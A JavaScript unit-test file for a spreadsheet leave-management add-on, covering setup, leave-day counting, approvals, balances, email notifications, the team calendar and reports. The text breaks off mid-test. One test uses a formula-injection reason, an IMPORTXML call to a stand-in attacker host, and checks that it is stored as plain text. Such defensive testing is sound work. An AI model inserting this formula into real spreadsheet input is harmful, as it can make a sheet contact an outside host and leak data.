// Unit tests for LeaveFlow's server code, run against the in-memory Apps Script mock.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { createAddonRuntime } from '../tools/gas-mock/index.mjs';

const SRC = fileURLToPath(new URL('../src/', import.meta.url));
const EMPLOYEE_HEADERS = ['Employee ID', 'First Name', 'Last Name', 'Email', 'Department', 'Manager Email', 'Start Date', 'Employment Status', 'Annual Leave Entitlement'];
const REQUEST_HEADERS = ['Request ID', 'Employee ID', 'Employee Name', 'Leave Type', 'Start Date', 'End Date', 'Days Requested', 'Reason', 'Status', 'Manager Email', 'Submitted Date', 'Approved Date', 'Approved By', 'Comments'];
const noon = (y, m, d) => new Date(Date.UTC(y, m - 1, d, 12));

function newRuntime(options = {}) {
  const rt = createAddonRuntime(SRC, { spreadsheet: { name: 'HR', sheets: { Sheet1: [['Notes']] } }, user: { email: 'grace@acme.co' }, ...options });
  assert.equal(rt.loadError, null);
  rt.open('FULL');
  return rt;
}

/** Set up, then replace the example employees with a team whose addresses can receive email. */
function setUpTeam(options = {}, team = null) {
  const rt = newRuntime(options);
  assert.equal(rt.callFromClient('setupFromSidebar').success, true);
  rt.eval("SpreadsheetApp.getActive().getSheetByName('Employees').getRange('A2:I').clearContent()");
  rt.setValues('Employees', [EMPLOYEE_HEADERS].concat(team || [
    ['E100', 'Ada', 'Lovelace', 'ada@acme.co', 'Engineering', 'grace@acme.co', noon(2019, 1, 7), 'Active', 20],
    ['E200', 'Alan', 'Turing', 'alan@acme.co', 'Research', 'grace@acme.co', noon(2020, 5, 4), 'Active', 25],
  ]));
  return rt;
}

const leave = overrides => ({ employeeId: 'E100', leaveType: 'Annual Leave', startDate: '2024-06-10', endDate: '2024-06-14', reason: 'Holiday', ...overrides });
const requestRows = rt => rt.values('Leave Requests').slice(1);
const column = (rt, sheet, header) => rt.values(sheet)[0].indexOf(header);
const errorOf = fn => {
  try {
    fn();
  } catch (e) {
    return e.message;
  }
  assert.fail('expected an error');
};
const currentYear = rt => Number(rt.callFromClient('getLeaveData').leaveYear.label);
/** First date on or after y-m-d that falls on the weekday (0 = Sunday). */
function onWeekday(y, m, d, weekday) {
  const date = new Date(Date.UTC(y, m - 1, d));
  while (date.getUTCDay() !== weekday) date.setUTCDate(date.getUTCDate() + 1);
  return date.toISOString().slice(0, 10);
}
const addDays = (key, n) => new Date(Date.parse(key) + n * 86400000).toISOString().slice(0, 10);
/** Monday-Friday days between two dates, counted independently of the add-on. */
function weekdaysBetween(from, to) {
  let count = 0;
  for (let key = from; key <= to; key = addDays(key, 1)) if (![0, 6].includes(new Date(key).getUTCDay())) count++;
  return count;
}
const balanceOf = (rt, employeeId, type) => rt.callFromClient('getLeaveBalances', employeeId).balances.find(b => b.leaveType === type);

test('onOpen builds the add-on menu in AuthMode.NONE, and every dialog opens', () => {
  const rt = createAddonRuntime(SRC);
  const items = rt.open('NONE');
  assert.deepEqual(items.map(i => i.caption), ['Open LeaveFlow', 'Submit Leave Request', 'View Team Calendar', 'Setup Leave System', 'Recalculate Balances', 'Leave Settings', 'Apply Accrual and Carry-Over', 'Manage Approvers', 'Generate Reports', 'Help']);
  assert.ok(rt.state.menus.at(-1).isAddon);
  for (const item of items) assert.ok(rt.hasFunction(item.functionName), item.functionName);

  const opened = {};
  const markers = { openSidebar: /Pending Requests/, showLeaveRequestForm: /Submit request/, showTeamCalendar: /This month/, showLeaveSettings: /Working days/, showHelp: /Getting started/ };
  for (const [fn, marker] of Object.entries(markers)) {
    rt.call(fn);
    opened[fn] = rt.lastUi();
    assert.match(opened[fn].html, marker, `${fn} renders its page`);
  }
  assert.equal(opened.openSidebar.type, 'sidebar');
  assert.equal(opened.showLeaveRequestForm.title, 'Submit Leave Request');
  assert.match(opened.showHelp.html, /Setup Leave System/);
  assert.ok(Object.values(opened).every(ui => /\.btn \{/.test(ui.html)), 'every page includes the shared styles');
});

test('setup creates the sheets with headers, labelled example employees and a balance for each of them', () => {
  const rt = newRuntime({ timeZone: 'America/Los_Angeles' });
  rt.call('setupLeaveSystem');
  assert.equal(rt.state.alerts.at(-1).title, 'Setup Complete');
  assert.deepEqual(rt.sheetNames(), ['Sheet1', 'Employees', 'Leave Types', 'Leave Requests', 'Holidays', 'Leave Balances', 'Team Calendar']);
  assert.deepEqual(rt.values('Employees')[0], EMPLOYEE_HEADERS);
  assert.deepEqual(rt.values('Leave Requests')[0], REQUEST_HEADERS);
  assert.deepEqual(rt.values('Holidays')[0], ['Date', 'Holiday Name', 'Repeats Every Year']);

  const examples = rt.values('Employees').slice(1);
  assert.equal(examples.length, 3);
  for (const row of examples) {
    assert.match(row[2], /\(Example\)$/);
    assert.match(row[3], /@example\.com$/);
    assert.match(row[5], /@example\.com$/);
  }
  assert.equal(examples[0][6].toISOString(), '2023-01-15T08:00:00.000Z', 'start date is midnight in the spreadsheet time zone');
  assert.deepEqual(rt.values('Leave Types').slice(1).map(r => [r[0], r[2], r[3]]), [
    ['Annual Leave', 25, 'Yes'], ['Sick Leave', 10, 'No'], ['Personal Leave', 5, 'Yes'], ['Maternity Leave', 90, 'Yes'], ['Paternity Leave', 14, 'Yes'],
  ]);

  const balances = rt.values('Leave Balances');
  assert.deepEqual(balances[0], ['Employee ID', 'Employee Name', 'Leave Type', 'Leave Year', 'Entitlement', 'Taken', 'Pending', 'Available', 'Last Updated']);
  assert.equal(balances.length, 1 + 3 * 5);
  assert.deepEqual(balances[1].slice(0, 8), ['EMP001', 'John Smith (Example)', 'Annual Leave', String(currentYear(rt)), 25, 0, 0, 25]);
  const protections = rt.eval("['Leave Balances', 'Team Calendar'].map(n => SpreadsheetApp.getActive().getSheetByName(n).getProtections(SpreadsheetApp.ProtectionType.SHEET).map(p => p.isWarningOnly()))");
  assert.deepEqual(JSON.parse(JSON.stringify(protections)), [[true], [true]], 'calculated sheets warn before manual edits');
});

test('running setup again keeps all data, and an existing Employees sheet gets no example rows', () => {
  const rt = setUpTeam();
  rt.callFromClient('submitLeaveRequest', leave());
  const before = ['Employees', 'Leave Types', 'Leave Requests', 'Leave Balances', 'Team Calendar'].map(n => rt.values(n));
  rt.call('setupLeaveSystem');
  assert.match(rt.state.alerts.at(-1).prompt, /nothing was changed/);
  assert.deepEqual(['Employees', 'Leave Types', 'Leave Requests', 'Leave Balances', 'Team Calendar'].map(n => rt.values(n)), before);

  const own = newRuntime({ spreadsheet: { sheets: { Employees: [EMPLOYEE_HEADERS, ['X1', 'Grace', 'Hopper', 'grace@acme.co', 'Navy', '', noon(2021, 2, 1), 'Active', 30]] } } });
  assert.deepEqual(own.callFromClient('setupFromSidebar').created, ['Leave Types', 'Leave Requests', 'Holidays', 'Leave Balances', 'Team Calendar']);
  assert.equal(own.values('Employees').length, 2);
  assert.equal(own.values('Leave Balances')[1][4], 30, 'the balance uses her own entitlement');
});

test('before setup the sidebar offers setup, and other commands explain what to do', () => {
  const rt = newRuntime();
  assert.deepEqual(rt.callFromClient('getLeaveData'), { setupNeeded: true, missing: ['Employees', 'Leave Types', 'Leave Requests'] });
  assert.equal(rt.callFromClient('getTeamCalendar', '').setupNeeded, true);
  assert.match(errorOf(() => rt.callFromClient('submitLeaveRequest', leave())), /Setup Leave System first/);
  assert.match(errorOf(() => rt.callFromClient('getLeaveBalances', 'E100')), /Setup Leave System first/);
  rt.call('generateReports');
  assert.match(rt.state.alerts.at(-1).prompt, /Setup Leave System first/);
  rt.call('recalculateBalances');
  assert.match(rt.state.alerts.at(-1).prompt, /Setup Leave System first/);
  assert.deepEqual(rt.state.clientProblems, []);
});

test('working days skip weekends and holidays, across months and leap days', () => {
  const rt = setUpTeam();
  const days = (startDate, endDate, extra = {}) => rt.callFromClient('previewLeaveRequest', leave({ startDate, endDate, ...extra })).days;
  assert.equal(days('2024-06-14', '2024-06-17'), 2, 'Friday to Monday is two days');
  assert.equal(days('2024-06-10', '2024-06-21'), 10, 'two working weeks');
  assert.equal(days('2024-01-29', '2024-02-09'), 10, 'a range across two months');
  assert.equal(days('2024-02-26', '2024-03-01'), 5, '29 February 2024 is a working day');
  assert.equal(days('2023-02-27', '2023-03-03'), 5);
  assert.equal(days('2024-12-30', '2025-01-03'), 5, 'a range across the new year');

  rt.setValues('Holidays', [['Date', 'Holiday'], [noon(2024, 12, 25), 'Christmas Day'], [noon(2024, 12, 26), 'Boxing Day']]);
  assert.equal(days('2024-12-23', '2024-12-27'), 3, 'holidays are not counted');
  assert.match(errorOf(() => days('2024-12-25', '2024-12-26')), /no working days/);
  assert.match(errorOf(() => days('2024-06-15', '2024-06-16')), /no working days/);

  rt.callFromClient('saveSettings', { workingDays: [0, 1, 2, 3, 4], leaveYearStartMonth: 1, prorateNewStarters: true, blockInsufficientBalance: true, notifyManagers: true, notifyEmployees: true });
  assert.equal(days('2024-06-14', '2024-06-17'), 2, 'with a Sunday-Thursday week, Friday and Saturday are off');
  assert.equal(days('2024-06-16', '2024-06-16'), 1);
});

test('dates and ranges are validated with clear messages', () => {
  const rt = setUpTeam();
  const preview = overrides => errorOf(() => rt.callFromClient('previewLeaveRequest', leave(overrides)));
  assert.match(preview({ employeeId: '' }), /choose an employee/);
  assert.match(preview({ employeeId: 'NOBODY' }), /"NOBODY" is not in the Employees sheet/);
  assert.match(preview({ leaveType: '' }), /choose a leave type/);
  assert.match(preview({ leaveType: 'Gardening Leave' }), /"Gardening Leave" is not in the Leave Types sheet/);
  assert.match(preview({ startDate: '2024-02-30' }), /valid start date/);
  assert.match(preview({ endDate: '15/06/2024' }), /valid end date/);
  assert.match(preview({ startDate: '2024-06-20', endDate: '2024-06-10' }), /end date is before the start date/);
  assert.match(preview({ startDate: '2024-01-01', endDate: '2025-06-30' }), /at most 366 days/);
  assert.match(preview({ halfDay: true }), /half day must start and end on the same date/);

  rt.setValues('Employees', [EMPLOYEE_HEADERS, ['E100', 'Ada', 'Lovelace', 'ada@acme.co', 'Engineering', 'grace@acme.co', noon(2019, 1, 7), 'Left', 20]]);
  assert.match(preview({}), /not an active employee/);
  assert.equal(rt.callFromClient('getLeaveData').employees.length, 1, 'inactive employees are not offered');
  assert.equal(requestRows(rt).length, 0, 'nothing was saved');
});

test('dates are stored at midnight in the spreadsheet time zone, also across a DST change', () => {
  for (const [timeZone, startIso] of [['Asia/Tokyo', '2024-03-07T15:00:00.000Z'], ['America/New_York', '2024-03-08T05:00:00.000Z']]) {
    const rt = setUpTeam({ timeZone });
    rt.callFromClient('submitLeaveRequest', leave({ startDate: '2024-03-08', endDate: '2024-03-11' }));
    const row = requestRows(rt)[0];
    assert.equal(row[4].toISOString(), startIso, timeZone);
    assert.equal(row[6], 2);
    const view = rt.callFromClient('getLeaveData').pending[0];
    assert.equal(view.startDate, '2024-03-08');
    assert.equal(view.endDate, '2024-03-11', `${timeZone}: the end date survives the change to summer time`);
    assert.equal(view.dateText, 'Fri 8 Mar - Mon 11 Mar 2024');
  }
  const ny = setUpTeam({ timeZone: 'America/New_York' });
  ny.callFromClient('submitLeaveRequest', leave({ startDate: '2024-03-08', endDate: '2024-03-11' }));
  assert.equal(requestRows(ny)[0][5].toISOString(), '2024-03-11T04:00:00.000Z', 'Monday after the DST change is midnight EDT');
});

test('a submitted request is saved as text, gets the next ID, and counts as pending', () => {
  const rt = setUpTeam();
  const year = currentYear(rt);
  const monday = onWeekday(year, 3, 1, 1);
  const friday = addDays(monday, 4);
  const result = rt.callFromClient('submitLeaveRequest', leave({ startDate: monday, endDate: friday, reason: '=IMPORTXML("http://evil.example","//a")' }));
  assert.equal(result.requestId, 'LR0001');
  assert.equal(result.status, 'Pending');
  assert.match(result.message, /LR0001 submitted for approval: 5 days/);

  const row = requestRows(rt)[0];
  assert.deepEqual([row[0], row[1], row[2], row[3], row[6], row[7], row[8], row[9]],
    ['LR0001', 'E100', 'Ada Lovelace', 'Annual Leave', 5, '=IMPORTXML("http://evil.example","//a")', 'Pending', 'grace@acme.co']);
  assert.deepEqual(rt.formulas('Leave Requests'), [], 'the reason is text, not a formula');
  assert.ok(row[10] instanceof Date, 'submitted date is recorded');

  assert.deepEqual(balanceOf(rt, 'E100', 'Annual Leave'), { leaveType: 'Annual Leave', entitlement: 20, taken: 0, pending: 5, available: 15 });
  const sheetRow = rt.values('Leave Balances').find(r => r[0] === 'E100' && r[2] === 'Annual Leave');
  assert.deepEqual(sheetRow.slice(4, 8), [20, 0, 5, 15], 'the Leave Balances sheet is updated');

  const clash = errorOf(() => rt.callFromClient('submitLeaveRequest', leave({ startDate: friday, endDate: addDays(friday, 3) })));
  assert.match(clash, /already has pending leave .* \(LR0001\)/);
  assert.equal(rt.callFromClient('submitLeaveRequest', leave({ employeeId: 'e200', startDate: monday, endDate: monday })).requestId, 'LR0002', 'IDs are matched without case');
});

test('requests beyond the balance are refused, unless the setting allows them with a warning', () => {
  const rt = setUpTeam();
  const year = currentYear(rt);
  const monday = onWeekday(year, 5, 1, 1);
  rt.callFromClient('submitLeaveRequest', leave({ startDate: monday, endDate: addDays(monday, 11) })); // 10 days
  rt.callFromClient('submitLeaveRequest', leave({ startDate: addDays(monday, 14), endDate: addDays(monday, 25) })); // 10 more: 20 of 20
  const refused = errorOf(() => rt.callFromClient('submitLeaveRequest', leave({ startDate: addDays(monday, 28), endDate: addDays(monday, 28) })));
  assert.equal(refused, `Not enough Annual Leave: Ada Lovelace has 0 days left in leave year ${year}, and this request needs 1 day.`);

  const unlimited = rt.callFromClient('previewLeaveRequest', leave({ leaveType: 'Sick Leave', startDate: addDays(monday, 28), endDate: addDays(monday, 28) }));
  assert.match(unlimited.balanceText, /Sick Leave: 9 of 10 days left after this request/);

  rt.callFromClient('saveSettings', { workingDays: [1, 2, 3, 4, 5], leaveYearStartMonth: 1, prorateNewStarters: true, blockInsufficientBalance: false, notifyManagers: true, notifyEmployees: true });
  const preview = rt.callFromClient('previewLeaveRequest', leave({ startDate: addDays(monday, 28), endDate: addDays(monday, 29) }));
  assert.equal(preview.warning, 'This is 2 days more than the available balance.');
  rt.callFromClient('submitLeaveRequest', leave({ startDate: addDays(monday, 28), endDate: addDays(monday, 29) }));
  assert.equal(balanceOf(rt, 'E100', 'Annual Leave').available, -2);
  assert.match(rt.state.emails.at(-1).body, /2 days more than the available balance/);
});

test('approval moves days from pending to taken, records the approver and emails the employee', () => {
  const rt = setUpTeam({ user: { email: 'grace@acme.co' } });
  const year = currentYear(rt);
  const monday = onWeekday(year, 4, 1, 1);
  const { requestId } = rt.callFromClient('submitLeaveRequest', leave({ startDate: monday, endDate: addDays(monday, 2) }));
  const toManager = rt.state.emails.at(-1);
  assert.equal(toManager.to, 'grace@acme.co');
  assert.match(toManager.subject, /^Leave request LR0001: Ada Lovelace, Annual Leave, /);
  assert.match(toManager.body, /waiting for your approval/);
  assert.match(toManager.body, /Days: 3 days/);
  assert.match(toManager.body, /Annual Leave: 17 of 20 days left after this request/);
  assert.match(toManager.body, /https:\/\/docs\.google\.com\/spreadsheets\//);

  const result = rt.callFromClient('updateRequestStatus', requestId, 'Approved', '+1 enjoy');
  assert.match(result.message, /LR0001 approved\. Ada Lovelace was notified by email/);
  const row = requestRows(rt)[0];
  assert.equal(row[8], 'Approved');
  assert.ok(row[11] instanceof Date);
  assert.equal(row[12], 'grace@acme.co', 'the signed-in user is the approver');
  assert.equal(row[13], '+1 enjoy', 'comments are stored as text');
  assert.deepEqual(balanceOf(rt, 'E100', 'Annual Leave'), { leaveType: 'Annual Leave', entitlement: 20, taken: 3, pending: 0, available: 17 });

  const toEmployee = rt.state.emails.at(-1);
  assert.equal(toEmployee.to, 'ada@acme.co');
  assert.equal(toEmployee.subject, 'Your leave request LR0001 was approved');
  assert.match(toEmployee.body, /approved by grace@acme\.co/);
  assert.match(toEmployee.body, /Comments: \+1 enjoy/);
  assert.match(toEmployee.body, new RegExp(`Annual Leave left: 17 of 20 days \\(leave year ${year}\\)`));

  assert.match(errorOf(() => rt.callFromClient('updateRequestStatus', requestId, 'Approved', '')), /LR0001 is approved; only pending requests/);
  assert.match(errorOf(() => rt.callFromClient('updateRequestStatus', requestId, 'Rejected', 'late')), /only pending requests/);
  assert.equal(balanceOf(rt, 'E100', 'Annual Leave').taken, 3, 'a second decision changes nothing');
  assert.match(errorOf(() => rt.callFromClient('updateRequestStatus', 'LR0404', 'Approved', '')), /LR0404 is not in the Leave Requests sheet/);
  assert.match(errorOf(() => rt.callFromClient('updateRequestStatus', requestId, 'Maybe', '')), /Approved or Rejected/);
});

test('rejection needs a reason, releases the days and tells the employee why', () => {
  const rt = setUpTeam();
  const { requestId } = rt.callFromClient('submitLeaveRequest', leave({ employeeId: 'E200' }));
  assert.match(errorOf(() => rt.callFromClient('updateRequestStatus', requestId, 'Rejected', '  ')), /reason for rejecting/);
  rt.callFromClient('updateRequestStatus', requestId, 'Rejected', 'Release week');
  assert.equal(requestRows(rt)[0][8], 'Rejected');
  const email = rt.state.emails.at(-1);
  assert.deepEqual([email.to, email.subject], ['alan@acme.co', 'Your leave request LR0001 was rejected']);
  assert.match(email.body, /Comments: Release week/);
  assert.equal(rt.callFromClient('getLeaveData').stats.pending, 0);
});

test('leave types that need no approval are approved at once, and half days count 0.5', () => {
  const rt = setUpTeam();
  const year = currentYear(rt);
  const wednesday = onWeekday(year, 2, 1, 3);
  const result = rt.callFromClient('submitLeaveRequest', leave({ leaveType: 'Sick Leave', startDate: wednesday, endDate: wednesday, halfDay: true, reason: '' }));
  assert.equal(result.status, 'Approved');
  assert.match(result.message, /approved automatically .*: 0\.5 days/);
  const row = requestRows(rt)[0];
  assert.deepEqual([row[6], row[8], row[12]], [0.5, 'Approved', 'Automatic (no approval needed)']);
  assert.match(rt.state.emails.at(-1).subject, /^Leave recorded LR0001/);
  assert.deepEqual(balanceOf(rt, 'E100', 'Sick Leave'), { leaveType: 'Sick Leave', entitlement: 10, taken: 0.5, pending: 0, available: 9.5 });
  const calendar = rt.values('Team Calendar').slice(1);
  assert.deepEqual(calendar.map(r => [r[1], r[2], r[3]]), [['Ada Lovelace', 'Sick Leave (half day)', 'Approved']]);
  assert.match(errorOf(() => rt.callFromClient('previewLeaveRequest', leave({ startDate: onWeekday(year, 2, 1, 6), endDate: onWeekday(year, 2, 1, 6), halfDay: true }))), /no working days/);
});

test('balances are per leave year: last year does not count, prorated starters, split requests', () => {
  const team = [
    ['E100', 'Ada', 'Lovelace', 'ada@acme.co', 'Engineering', 'grace@acme.co', noon(2019, 1, 7), 'Active', 20],
    ['E300', 'Katherine', 'Johnson', 'kj@acme.co', 'Research', 'grace@acme.co', null, 'Active', 25],
  ];
  const rt = setUpTeam({}, team);
  const year = currentYear(rt);
  rt.eval(`SpreadsheetApp.getActive().getSheetByName('Employees').getRange('G3').setValue(Utilities.parseDate('${year}-07-01', 'America/New_York', 'yyyy-MM-dd'))`);
  assert.equal(balanceOf(rt, 'E300', 'Annual Leave').entitlement, 12.5, 'started on 1 July: 184 of 365/366 days, rounded to the nearest half day');
  assert.equal(balanceOf(rt, 'E300', 'Sick Leave').entitlement, 10, 'only Annual Leave is prorated');

  const lastYear = onWeekday(year - 1, 9, 1, 1);
  const { requestId } = rt.callFromClient('submitLeaveRequest', leave({ startDate: lastYear, endDate: addDays(lastYear, 4) }));
  rt.callFromClient('updateRequestStatus', requestId, 'Approved', '');
  assert.equal(balanceOf(rt, 'E100', 'Annual Leave').taken, 0, 'leave taken last year does not reduce this year');

  const from = `${year - 1}-12-28`;
  const to = `${year}-01-04`;
  const split = rt.callFromClient('submitLeaveRequest', leave({ startDate: from, endDate: to }));
  assert.equal(requestRows(rt).at(-1)[6], weekdaysBetween(from, to));
  rt.callFromClient('updateRequestStatus', split.requestId, 'Approved', '');
  assert.equal(balanceOf(rt, 'E100', 'Annual Leave').taken, weekdaysBetween(`${year}-01-01`, to), 'only the days in this leave year count');

  rt.callFromClient('saveSettings', { workingDays: [1, 2, 3, 4, 5], leaveYearStartMonth: 4, prorateNewStarters: false, blockInsufficientBalance: true, notifyManagers: false, notifyEmployees: false });
  const balances = rt.callFromClient('getLeaveBalances', 'E300');
  assert.match(balances.leaveYear, /^\d{4}\/\d{2}$/);
  assert.match(balances.rangeText, /^1 Apr \d{4} - 31 Mar \d{4}$/);
  assert.equal(balances.balances[0].entitlement, 25, 'proration can be turned off');
});

test('cancelling releases the days, updates the calendar and notifies the manager', () => {
  const rt = setUpTeam();
  const year = currentYear(rt);
  const monday = onWeekday(year, 10, 1, 1);
  const { requestId } = rt.callFromClient('submitLeaveRequest', leave({ startDate: monday, endDate: addDays(monday, 4) }));
  rt.callFromClient('updateRequestStatus', requestId, 'Approved', 'ok');
  assert.equal(rt.values('Team Calendar').length, 1 + 5);

  const result = rt.callFromClient('cancelLeaveRequest', requestId);
  assert.match(result.message, /LR0001 cancelled\. The manager \(grace@acme\.co\) was notified/);
  const row = requestRows(rt)[0];
  assert.equal(row[8], 'Cancelled');
  assert.match(row[13], /^ok \| Cancelled by grace@acme\.co on \d{4}-\d{2}-\d{2}$/);
  assert.equal(rt.values('Team Calendar').length, 1, 'the calendar no longer shows the leave');
  assert.equal(balanceOf(rt, 'E100', 'Annual Leave').available, 20);
  assert.match(rt.state.emails.at(-1).body, /approved leave request was cancelled by grace@acme\.co/);
  assert.match(errorOf(() => rt.callFromClient('cancelLeaveRequest', requestId)), /only pending or approved requests can be cancelled/);
});

test('notifications skip example and invalid addresses, respect the settings and the mail quota', () => {
  const rt = setUpTeam({}, [
    ['E100', 'Ada', 'Lovelace', 'ada@acme.co', 'Engineering', 'manager@example.com', noon(2019, 1, 7), 'Active', 20],
    ['E200', 'Alan', 'Turing', 'not-an-address', 'Research', 'grace at acme', noon(2020, 5, 4), 'Active', 25],
  ]);
  const first = rt.callFromClient('submitLeaveRequest', leave());
  assert.match(first.message, /No email was sent: manager@example\.com is an example address/);
  const second = rt.callFromClient('submitLeaveRequest', leave({ employeeId: 'E200' }));
  assert.match(second.message, /No email was sent: "grace at acme" is not a valid email address/);
  rt.callFromClient('saveSettings', { workingDays: [1, 2, 3, 4, 5], leaveYearStartMonth: 1, prorateNewStarters: true, blockInsufficientBalance: true, notifyManagers: true, notifyEmployees: true, approvers: 'grace@acme.co' });
  assert.match(rt.callFromClient('updateRequestStatus', second.requestId, 'Approved', '').message, /"not-an-address" is not a valid email address/);
  assert.equal(rt.state.emails.length, 0);

  rt.callFromClient('saveSettings', { workingDays: [1, 2, 3, 4, 5], leaveYearStartMonth: 1, prorateNewStarters: true, blockInsufficientBalance: true, notifyManagers: false, notifyEmployees: false });
  rt.callFromClient('updateRequestStatus', first.requestId, 'Approved', '');
  assert.equal(rt.state.emails.length, 0, 'no email when notifications are off');

  const noQuota = setUpTeam({ mailQuota: 0 });
  const saved = noQuota.callFromClient('submitLeaveRequest', leave());
  assert.match(saved.message, /submitted for approval.*daily email quota/);
  assert.equal(requestRows(noQuota).length, 1, 'the request is saved even when no email can be sent');
});

test('request IDs are sequential and never reused, and duplicate IDs are refused', () => {
  const rt = setUpTeam();
  const ids = [];
  for (let week = 0; week < 30; week++) {
    const monday = addDays('2023-01-02', week * 7);
    ids.push(rt.callFromClient('submitLeaveRequest', leave({ leaveType: 'Maternity Leave', startDate: monday, endDate: monday })).requestId);
  }
  assert.equal(new Set(ids).size, 30);
  assert.deepEqual([ids[0], ids[29]], ['LR0001', 'LR0030']);
  rt.eval("SpreadsheetApp.getActive().getSheetByName('Leave Requests').deleteRow(31)");
  assert.equal(rt.callFromClient('submitLeaveRequest', leave({ startDate: '2023-12-04', endDate: '2023-12-04' })).requestId, 'LR0031', 'a deleted ID is not reused');

  rt.eval("SpreadsheetApp.getActive().getSheetByName('Leave Requests').getRange('A3').setValue('LR0001')");
  assert.match(errorOf(() => rt.callFromClient('updateRequestStatus', 'LR0001', 'Approved', '')), /2 rows of the Leave Requests sheet have the ID LR0001/);
});

test('employee IDs typed as numbers or with leading zeros keep matching', () => {
  const rt = setUpTeam({}, [
    [1001, 'Ada', 'Lovelace', 'ada@acme.co', 'Engineering', 'grace@acme.co', noon(2019, 1, 7), '', 20],
    ["'007", 'James', 'Bond', 'jb@acme.co', 'Field', 'grace@acme.co', noon(2019, 1, 7), 'active', 30],
  ]);
  assert.deepEqual(rt.callFromClient('getLeaveData').employees.map(e => e.id), ['1001', '007'], 'blank and lower-case statuses count as active');
  const ada = rt.callFromClient('submitLeaveRequest', leave({ employeeId: '1001' }));
  const bond = rt.callFromClient('submitLeaveRequest', leave({ employeeId: '007', reason: '2024-06-01' }));
  assert.deepEqual(requestRows(rt).map(r => [r[1], r[7]]), [['1001', 'Holiday'], ['007', '2024-06-01']], 'IDs and reasons stay text');
  rt.callFromClient('updateRequestStatus', bond.requestId, 'Approved', '');
  rt.callFromClient('updateRequestStatus', ada.requestId, 'Approved', '');
  assert.equal(rt.callFromClient('getLeaveData').stats.approved, 2);
});

test('the team calendar shows working days of approved and pending leave, with holidays', () => {
  const rt = setUpTeam();
  rt.setValues('Holidays', [['Date', 'Holiday'], [noon(2024, 6, 19), 'Juneteenth']]);
  const approved = rt.callFromClient('submitLeaveRequest', leave({ startDate: '2024-06-14', endDate: '2024-06-20' }));
  rt.callFromClient('updateRequestStatus', approved.requestId, 'Approved', '');
  rt.callFromClient('submitLeaveRequest', leave({ employeeId: 'E200', startDate: '2024-06-28', endDate: '2024-07-02' }));

  const sheet = rt.values('Team Calendar').slice(1).map(r => [r[0].toISOString().slice(0, 10), r[1], r[3]]);
  assert.deepEqual(sheet.map(r => r[0]), ['2024-06-14', '2024-06-17', '2024-06-18', '2024-06-20'], 'weekends and the holiday are skipped; pending leave is not listed');
  assert.equal(requestRows(rt)[0][6], 4);

  const june = rt.callFromClient('getTeamCalendar', '2024-06');
  assert.equal(june.title, 'June 2024');
  assert.deepEqual([june.previous, june.next], ['2024-05', '2024-07']);
  assert.equal(june.days.length, 30);
  const day = date => june.days.find(d => d.date === date);
  assert.deepEqual(day('2024-06-17').absences, [{ name: 'Ada Lovelace', leaveType: 'Annual Leave', status: 'Approved', halfDay: false }]);
  assert.deepEqual([day('2024-06-19').holiday, day('2024-06-19').absences.length], ['Juneteenth', 0]);
  assert.deepEqual([day('2024-06-15').workingDay, day('2024-06-15').absences.length], [false, 0]);
  assert.equal(day('2024-06-28').absences[0].status, 'Pending');
  assert.deepEqual(june.absences.map(a => [a.id, a.dateText]), [['LR0001', 'Fri 14 Jun - Thu 20 Jun 2024'], ['LR0002', 'Fri 28 Jun - Tue 2 Jul 2024']]);
  assert.equal(rt.callFromClient('getTeamCalendar', '').month, rt.callFromClient('getLeaveData').today.slice(0, 7));
  assert.match(errorOf(() => rt.callFromClient('getTeamCalendar', '2024-13')), /must look like 2024-06/);
});

test('Generate Reports writes days by employee, month and department for the leave year', () => {
  const rt = setUpTeam();
  const year = currentYear(rt);
  const monday = onWeekday(year, 3, 1, 1);
  const a = rt.callFromClient('submitLeaveRequest', leave({ startDate: monday, endDate: addDays(monday, 4) }));
  rt.callFromClient('updateRequestStatus', a.requestId, 'Approved', '');
  const sick = onWeekday(year, 5, 1, 2);
  rt.callFromClient('submitLeaveRequest', leave({ employeeId: 'E200', leaveType: 'Sick Leave', startDate: sick, endDate: sick }));
  rt.callFromClient('submitLeaveRequest', leave({ employeeId: 'E200', startDate: onWeekday(year, 6, 1, 1), endDate: onWeekday(year, 6, 1, 1) }));

  rt.call('generateReports');
  assert.match(rt.state.toasts.at(-1).message, new RegExp(`leave year ${year} is on the "Leave Report" sheet`));
  const report = rt.values('Leave Report');
  assert.match(report[0][0], new RegExp(`^Leave report: leave year ${year} \\(1 Jan ${year} - 31 Dec ${year}\\)$`));
  const header = report.findIndex(r => r[0] === 'Employee ID');
  assert.deepEqual(report[header].slice(0, 11), ['Employee ID', 'Employee', 'Department', 'Annual Leave', 'Sick Leave', 'Personal Leave', 'Maternity Leave', 'Paternity Leave', 'Total taken', 'Pending', 'Annual Leave left']);
  assert.deepEqual(report[header + 1].slice(0, 11), ['E100', 'Ada Lovelace', 'Engineering', 5, 0, 0, 0, 0, 5, 0, 15]);
  assert.deepEqual(report[header + 2].slice(0, 11), ['E200', 'Alan Turing', 'Research', 0, 1, 0, 0, 0, 1, 1, 24]);

  const months = report.findIndex(r => r[0] === 'Month');
  assert.deepEqual(report.slice(months + 1, months + 13).map(r => r[0]), ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'].map(m => `${m} ${year}`));
  assert.deepEqual(report[months + 3].slice(0, 7), [`Mar ${year}`, 5, 0, 0, 0, 0, 5]);
  assert.deepEqual(report[months + 5].slice(0, 7), [`May ${year}`, 0, 1, 0, 0, 0, 1]);
  const departments = report.findIndex(r => r[0] === 'Department');
  assert.deepEqual(report.slice(departments + 1, departments + 3).map(r => r.slice(0, 4)), [['Engineering', 1, 5, 5], ['Research', 1, 1, 1]]);
});

test('settings are validated, saved for the spreadsheet and reach the dialog as plain data', () => {
  const rt = setUpTeam();
  const defaults = rt.callFromClient('getSettings');
  assert.deepEqual(defaults, {
    workingDays: [1, 2, 3, 4, 5], leaveYearStartMonth: 1, leaveYearStartDay: 1,
    accrual: { leaveType: 'Annual Leave', frequency: 'monthly', rate: 0, maxBalance: null, carryOverCap: 0 },
    prorateNewStarters: true, blockInsufficientBalance: true, notifyManagers: true, notifyEmployees: true,
    approvers: [], holidays: [], holidaysSheetExists: true, workingWeekLabel: 'Mon, Tue, Wed, Thu, Fri',
    leaveTypes: ['Annual Leave', 'Sick Leave', 'Personal Leave', 'Maternity Leave', 'Paternity Leave'],
  });
  assert.match(errorOf(() => rt.callFromClient('saveSettings', { workingDays: [], leaveYearStartMonth: 1 })), /at least one working day/);
